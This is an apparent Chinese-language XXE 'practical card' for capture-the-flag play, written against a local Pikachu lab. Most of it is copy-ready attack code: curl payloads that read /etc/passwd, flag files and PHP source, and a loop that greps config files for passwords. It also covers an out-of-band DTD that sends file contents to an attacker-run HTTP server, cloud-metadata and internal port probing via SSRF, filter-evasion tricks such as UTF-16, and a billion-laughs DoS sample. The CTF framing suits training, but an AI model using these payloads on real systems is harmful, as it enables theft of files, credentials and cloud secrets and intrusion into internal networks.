# XXE 实战卡

> 一句话：**页面收 XML 时，你在 XML 里声明一个「外部实体」，服务器就去读你指定的文件并回显。**
> 原理：`<!ENTITY xxe SYSTEM "file:///flag">` → 解析器把 `/flag` 的内容填进实体 → 你收到 flag。

---

# 1 三十秒判断

## 1.1 三个信号（中一个就是）

| 信号 | 长什么样 |
|---|---|
| 页面有「提交 XML」的输入框 | `<input name="xml">` 或 textarea |
| 接口要求 XML | `Content-Type: application/xml` / `text/xml` |
| 参数里是一段带尖括号的文本 | `<?xml version="1.0"?><root>...</root>` |

## 1.2 看着像但不一定是

| 现象 | 实际是什么 |
|---|---|
| `Content-Type: application/json` | JSON 接口，不是 XXE |
| 要传 `.xml` / `.docx` / `.svg` 文件 | **可能是**（这几种格式内部都是 XML） |
| 有 `SOAPAction` 头 | 可能是 SOAP，也走 XML |

## 1.3 一步验证

```bash
curl -s -X POST "http://目标/xxe.php" \
  --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>' \
  -d 'submit=1' | grep 'root:x:0:0'
```

| 结果 | 含义 |
|---|---|
| 出现 `root:x:0:0` | ✅ **洞成立，直接第 3 节** |
| 页面显示「XML 声明…都搞懂了吗」 | XML 格式错，检查引号/闭合 |
| 完全空白 / 只显示「提交成功」 | 无回显 → 第 4.1 节 OOB |
| 报 `simplexml_load_string()` 警告 | 语法错，检查是不是中文引号 |

---

# 2 三板斧

## 2.1 第一斧：最小 payload（背这一个）

```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
```

**逐段拆**：

| 部分 | 作用 |
|---|---|
| `<?xml version="1.0"?>` | XML 声明，必须有 |
| `<!DOCTYPE foo [...]>` | 定义 DTD，方括号里写实体 |
| `<!ENTITY xxe SYSTEM "file:///etc/passwd">` | 声明实体 `xxe`，内容是读这个文件 |
| `<foo>&xxe;</foo>` | 在文档里引用 `&xxe;` → 被替换成文件内容 |

> 根元素名 `foo` 随便起，**只要和 DOCTYPE 里的名字一致**。

## 2.2 第二斧：读任意文件

```bash
for F in /flag /flag.txt /flag.php /flag_rce.txt /root/flag /tmp/flag \
         /var/www/html/flag.txt /app/flag.txt; do
  R=$(curl -s -X POST "http://目标/xxe.php" \
      --data-urlencode "xml=<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file://$F\">]><foo>&xxe;</foo>" \
      -d 'submit=1' | grep -oE 'flag\{[^}]{1,120}\}' | head -1)
  [ -n "$R" ] && echo "✅ $F → $R"
done
```

## 2.3 第三斧：读 PHP 源码（filter）

```bash
curl -s -X POST "http://目标/xxe.php" \
  --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">]><foo>&xxe;</foo>' \
  -d 'submit=1' | grep -oE '[A-Za-z0-9+/=]{60,}' | head -1 | base64 -d
```

> 输出是 base64，**必须 `base64 -d`**。这一步能找到 flag 路径、库密码、隐藏接口。

---

# 3 拿 flag

## 3.1 顺序

```
① /etc/passwd          → 先证明洞成立
② /flag 系列            → 直接拿
③ 读 config.php         → 找 flag 路径 / 库密码
④ 读 index.php          → 找隐藏接口
⑤ 云元数据 / 内网        → 高级目标
```

## 3.2 flag 常见位置

```
file:///flag
file:///flag.txt
file:///flag.php
file:///flag_rce.txt
file:///root/flag
file:///tmp/flag
file:///var/www/html/flag.txt
file:///app/flag.txt
```

## 3.3 云服务器上（比赛偶尔考）

```bash
# 阿里云
?xml=...SYSTEM "http://100.100.100.200/latest/meta-data/"...
# AWS / 腾讯云 / 华为云
?xml=...SYSTEM "http://169.254.169.254/latest/meta-data/"...
```

---

# 4 特殊情况

## 4.1 无回显 → OOB 外带（二级参数实体）

**判断**：页面只显示「提交成功」，没有任何解析结果。

### 第一步：起服务（Kali 里）

```bash
mkdir -p /tmp/xxe && cd /tmp/xxe
cat > evil.dtd <<'EOF'
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag">
<!ENTITY % eval "<!ENTITY &#x25; send SYSTEM 'http://192.168.230.128:8000/?d=%file;'>">
%eval;
%send;
EOF
python3 -m http.server 8000
```

### 第二步：发 payload

```bash
curl -s -X POST "http://目标/xxe.php" \
  --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % ext SYSTEM "http://192.168.230.128:8000/evil.dtd">%ext;]><foo>test</foo>' \
  -d 'submit=1'
```

### 第三步：看 Kali 终端

```
192.168.230.128 - - [05/Dec/2026 17:30:00] "GET /?d=ZmxhZ3t4eGVfMjAyNn0= HTTP/1.1" 404 -
                                              ↑ base64，解码就是 flag
```

**为什么用二级实体**：XML 里参数实体（`%` 开头）**只能在 DTD 内部引用**，不能直接写在文档里。所以要「在 DTD 里定义 → 在 DTD 里展开 → 外带」。

## 4.2 被过滤怎么办

| 被拦 | 绕过 |
|---|---|
| `SYSTEM` 关键字 | 用 `PUBLIC`：`<!ENTITY xxe PUBLIC "-//x//" "file:///flag">` |
| `file://` | 用 `php://filter`（`convert.base64-encode`）、`php://fd/0` |
| `DOCTYPE` | 用外部 DTD：`<!DOCTYPE foo SYSTEM "http://你的IP/a.dtd">` |
| 大小写过滤 | `<!DoCtYpE>`、`SyStEm` |
| `<` `>` 被转义 | **整段 XML 用 UTF-16 编码**（见 4.3） |
| 长度限制 | 只读小文件，别一次读大文件 |

## 4.3 UTF-16 编码（杀手锏）

```bash
printf '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag">]><foo>&xxe;</foo>' \
  | iconv -f utf-8 -t utf-16le > /tmp/x.bin

curl -s -X POST "http://目标/xxe.php" --data-binary @/tmp/x.bin -d 'submit=1'
```

**原理**：过滤器按 UTF-8 找 `SYSTEM`，UTF-16 里 `S` 后面跟着 `\x00`，匹配不到；但解析器按 UTF-16 正确解析。

## 4.4 XXE 当 SSRF 用（探内网）

```bash
for P in 22 80 3306 6379 8080; do
  echo -n "端口 $P → "
  curl -s -X POST "http://目标/xxe.php" \
    --data-urlencode "xml=<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://127.0.0.1:$P/\">]><foo>&xxe;</foo>" \
    -d 'submit=1' | wc -c
done
```

**看字节数/报错差异**：能拿回内容 = 该端口有 HTTP 服务；报连接错误 = 端口关。

## 4.5 billion laughs（别用）

```xml
<?xml version="1.0"?><!DOCTYPE lolz [
<!ENTITY lol "lol">
<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]><lolz>&lol3;</lolz>
```

**会让靶场崩掉，比赛里一律不用。**

---

# 5 报错速查

| 你看到 | 含义 | 下一步 |
|---|---|---|
| `root:x:0:0` | ✅ 洞成立 | 换 flag 路径 |
| `flag{...}` | ✅ **拿到** | 复制提交 |
| 「XML声明、DTD文档类型定义…」 | 解析失败 | 检查引号是否中文、标签是否闭合 |
| 页面完全空白 | 无回显 | 4.1 OOB |
| `simplexml_load_string(): Entity: line 1` | XML 语法错 | 一行写完，别换行 |
| `failed to open stream: No such file` | 路径错 | 换 `/flag` `/flag.txt` |
| `failed to load external entity` | 外部实体被禁 | 试 `PUBLIC`、试 UTF-16 |
| `no such file or directory` | 路径不存在 | 先读 `/etc/passwd` 确认洞通 |
| 返回一长串 base64 | ✅ 走的是 filter | `base64 -d` 解码 |

---

# 6 靶场坐标（本机 pikachu）

| 页面 | 参数 | 说明 |
|---|---|---|
| `/vul/xxe/xxe_1.php` | POST `xml` + `submit` | **有回显**，解析结果直接打印 |
| `/vul/xxe/xxe.php` | — | 纯文字概述，不用管 |
| `/vul/xxe/flag.txt` | — | **可以 XXE 读到**（见实测） |
| `/flag_rce.txt` | — | web 根外的真目标 |

## 本机实测（全部通过）

```bash
B="http://localhost:8888/vul/xxe/xxe_1.php"

# ① 读 passwd
curl -s -X POST "$B" --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>' -d 'submit=1' | grep 'root:x:0:0'
# → root:x:0:0

# ② 读 flag（模块自带的）
curl -s -X POST "$B" --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/vul/xxe/flag.txt">]><foo>&xxe;</foo>' -d 'submit=1' | grep -oE 'flag\{[^}]*\}'
# → flag{xxe_entity_2026}

# ③ 读 web 根外的 flag
curl -s -X POST "$B" --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag_rce.txt">]><foo>&xxe;</foo>' -d 'submit=1' | grep -oE 'flag\{[^}]*\}'
# → flag{rce_exec_ping_2026}

# ④ 读源码
curl -s -X POST "$B" --data-urlencode 'xml=<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/app/vul/xxe/xxe_1.php">]><foo>&xxe;</foo>' -d 'submit=1' | grep -oE '[A-Za-z0-9+/=]{60,}' | head -1 | base64 -d | head -3
# → <?php
```

**靶场这一关的源码关键点**：

```php
$data = @simplexml_load_string($xml,'SimpleXMLElement',LIBXML_NOENT);
if($data){ $html.="<pre>{$data}</pre>"; }
```

- `LIBXML_NOENT` = **手动开启了外部实体解析**（libxml ≥ 2.9.0 默认关闭）
- `{$data}` = **解析结果原样打印 → 有回显**

---

# 7 口诀

```
页面收 XML  →  塞 DOCTYPE + ENTITY
先读 /etc/passwd  →  看到 root:x:0:0 就是通
file:///flag  →  拿到
无回显  →  起 http 服务 + 二级参数实体外带
被拦  →  UTF-16 编码 / PUBLIC / php://filter
八分钟  →  换题
```

## 8 分钟铁律

| 分钟 | 动作 |
|---|---|
| 0-1 | 确认输入是 XML（看页面 / 抓包看 Content-Type） |
| 1-3 | 发 `/etc/passwd` 最小 payload |
| 3-5 | 换 6 个 flag 路径 |
| 5-6 | 读 config.php / index.php 找线索 |
| 6-7 | 无回显 → 起 http 服务走 OOB |
| 7-8 | 被拦 → 试 UTF-16 / PUBLIC |
| **8** | **换题** |

---

# 8 复制区

## 8.1 改这一个变量

```bash
B="http://目标/xxe.php"
```

## 8.2 验证 + 读 flag

```bash
for F in /etc/passwd /flag /flag.txt /flag.php /flag_rce.txt /root/flag /tmp/flag /app/flag.txt; do
  R=$(curl -s -X POST "$B" \
      --data-urlencode "xml=<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file://$F\">]><foo>&xxe;</foo>" \
      -d 'submit=1')
  echo "$R" | grep -q 'root:x:0:0' && echo "✅ 洞成立（$F）"
  echo "$R" | grep -oE 'flag\{[^}]{1,120}\}' | head -1 | sed "s/^/   → /"
done
```

## 8.3 读源码

```bash
for F in /var/www/html/config.php /var/www/html/index.php /var/www/html/db.php /app/config.php; do
  echo "=== $F ==="
  curl -s -X POST "$B" \
    --data-urlencode "xml=<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/convert.base64-encode/resource=$F\">]><foo>&xxe;</foo>" \
    -d 'submit=1' | grep -oE '[A-Za-z0-9+/=]{40,}' | head -1 | base64 -d 2>/dev/null | grep -iE 'flag|pass|user|host' | head -5
done
```

## 8.4 OOB（起服务）

```bash
mkdir -p /tmp/xxe && cd /tmp/xxe
cat > evil.dtd <<'EOF'
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag">
<!ENTITY % eval "<!ENTITY &#x25; send SYSTEM 'http://192.168.230.128:8000/?d=%file;'>">
%eval;
%send;
EOF
python3 -m http.server 8000
```

## 8.5 UTF-16 绕过

```bash
printf '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///flag">]><foo>&xxe;</foo>' \
  | iconv -f utf-8 -t utf-16le > /tmp/x.bin
curl -s -X POST "$B" --data-binary @/tmp/x.bin -d 'submit=1' | grep -oE 'flag\{[^}]*\}'
```

---

# 9 常见坑

| 坑 | 说明 |
|---|---|
| XML 写成多行粘贴 | 有的页面会丢换行 → **一行写完** |
| 用了中文引号 `“”` | 解析失败，必须英文 `""` |
| 根元素名和 DOCTYPE 不一致 | `<!DOCTYPE foo [...]>` 但写了 `<bar>` → 失败 |
| 忘了 `-d 'submit=1'` | 页面 `if(isset($_POST['submit']))` 判断不过 → 什么都不发生 |
| `--data-urlencode` 没加 | XML 里的 `&` `<` 会被截断 |
| filter 输出没解码 | base64 一串，**要 `base64 -d`** |
| 直接开 `/vul/xxe/flag.txt` | 那也能看，但**比赛里 flag 不会这么放**，要找 `file://` 真路径 |
| 用 billion laughs | 会把靶场搞崩，比赛禁用 |
